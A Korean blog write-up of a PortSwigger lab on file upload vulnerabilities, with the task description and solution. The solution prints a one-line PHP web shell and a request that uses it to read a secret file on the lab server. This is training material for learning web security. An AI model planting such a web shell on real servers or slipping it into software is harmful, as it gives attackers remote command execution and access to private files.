---
title: "Remote code execution via web shell upload"
date: 2026-07-17 16:56:00 +0900
categories: ["PortSwigger", "File upload vulnerabilities"]
tags: []
render_with_liquid: false
notion_id: "3a0eaafe-e12e-8070-b46f-ca004e7ada98"
notion_url: "https://app.notion.com/p/Remote-code-execution-via-web-shell-upload-3a0eaafee12e8070b46fca004e7ada98"
notion_last_edited: "2026-12-30T13:20:00.000Z"
---

<div class="notion-page" markdown="1">

출처: <a href="https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload">https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload</a>

### 문제 설명
{: id="문제-설명"}

이 실습에는 취약한 이미지 업로드 기능이 있다. 이 기능은 사용자가 업로드한 파일을 서버의 파일 시스템에 저장하기 전에 어떠한 검증도 수행하지 않는다.

실습을 해결하려면 기본적인 PHP 웹 셸을 업로드하고 이를 사용하여 <code>/home/carlos/secret</code> 파일의 내용을 유출하라. 실습 배너에 제공된 버튼을 사용하여 이 비밀값을 제출하라.

다음 자격 증명을 사용하여 자신의 계정에 로그인할 수 있다. <code>wiener:peter</code>

<div class="notion-blank"></div>

<div class="notion-blank"></div>

### 문제 풀이
{: id="문제-풀이"}

프로필 업로드 기능에서 webshell.php 를 업로드 하면 다음과 같은 경로에서 확인 가능하다.

```php
<?php
    system($_GET['cmd']);
?>
```

![image](/assets/img/notion/3a0eaafee12e8070b46fca004e7ada98/image.png){: w="980" h="72" }

```php
/files/avatars/webshell.php?cmd=cat /home/carlos/secret
```

![image-2](/assets/img/notion/3a0eaafee12e8070b46fca004e7ada98/image-2.png){: w="956" h="1206" }

해당 값을 제출하면 lab이 완료된다.

</div>
